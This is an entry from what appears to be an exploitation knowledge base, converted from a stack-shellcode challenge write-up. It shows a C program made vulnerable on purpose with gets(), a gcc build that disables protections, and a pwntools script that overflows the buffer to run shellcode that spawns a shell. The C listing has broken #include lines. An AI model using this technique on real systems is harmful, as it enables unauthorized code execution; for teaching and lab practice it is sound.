---
id: challenge-stack-shellcode-be1238
name: Stack Shellcode
description: Stack shellcode is a technique used in binary exploitation where an attacker writes shellcode to a vulnerable program's stack and then modifies the Instruction Pointer (IP) or Extended Instruction Pointer (EIP) to point to the location of this shellcode, causing it to execute. This is a classic method used to gain unauthorized access or execute arbitrary commands on a target system. Here's a breakdown of the process, including a simple C example and how you might write a corresponding exploit using Python with pwntools.
category: pwn
triggers: [stack shellcode, buffer_overflow, unknown, stack, shellcode]
tools: [python, pwntools]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-c37a0774f419
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Stack Shellcode

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-c37a0774f419.json` (`TECH-A3786FD243779BE5`)
**Source validation:** `imported`

## When to use

- Stack Shellcode
- buffer_overflow
- Unknown

## Steps

### 1. C Example: A Vulnerable Program

Let's start with a simple example of a vulnerable C program: This program is vulnerable to a buffer overflow due to the use of the gets() function.

```bash
#include 
#include 

void vulnerable_function() {
    char buffer[64];
    gets(buffer); // Unsafe function that does not check for buffer overflow
}

int main() {
    vulnerable_function();
    printf("Returned safely\n");
    return 0;
}
```

### 2. Compilation

To compile this program while disabling various protections (to simulate a vulnerable environment), you can use the following command: fno-stack-protector: Disables stack protection. z execstack: Makes the stack executable, which is necessary for executing shellcode stored on the stack. no-pie: Disables Position Independent Executable, making it easier to predict the memory address where our shellcode will be located. m32: Compiles the program as a 32-bit executable, often used for simplicity in

```bash
gcc -m32 -fno-stack-protector -z execstack -no-pie -o vulnerable vulnerable.c
```

### 3. Python Exploit using Pwntools

Here's how you could write an exploit in Python using pwntools to perform a ret2shellcode attack: This script constructs a payload consisting of a NOP slide, the shellcode, and then overwrites the EIP with the address pointing to the NOP slide, ensuring the shellcode gets executed. The NOP slide (asm('nop')) is used to increase the chance that execution will "slide" into our shellcode regardless of the exact address. Adjust the p32() argument to the starting address of your buffer plus an offset

```python
from pwn import *

# Set up the process and context
binary_path = './vulnerable'
p = process(binary_path)
context.binary = binary_path
context.arch = 'i386' # Specify the architecture

# Generate the shellcode
shellcode = asm(shellcraft.sh()) # Using pwntools to generate shellcode for opening a shell

# Find the offset to EIP
offset = cyclic_find(0x6161616c) # Assuming 0x6161616c is the value found in EIP after a crash

# Prepare the payload
# The NOP slide helps to ensure that the execution flow hits the shellcode.
nop_slide = asm('nop') * (offset - len(shellcode))
payload = nop_slide + shellcode
payload += b'A' * (offset - len(payload))  # Adjust the payload size to exactly fill the buffer and overwrite EIP
payload += p32(0xffffcfb4) # Supossing 0xffffcfb4 will be inside NOP slide

# Send the payload
p.sendline(payload)
p.interactive()
```

## Placeholders to review

`EIP`, `NOP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
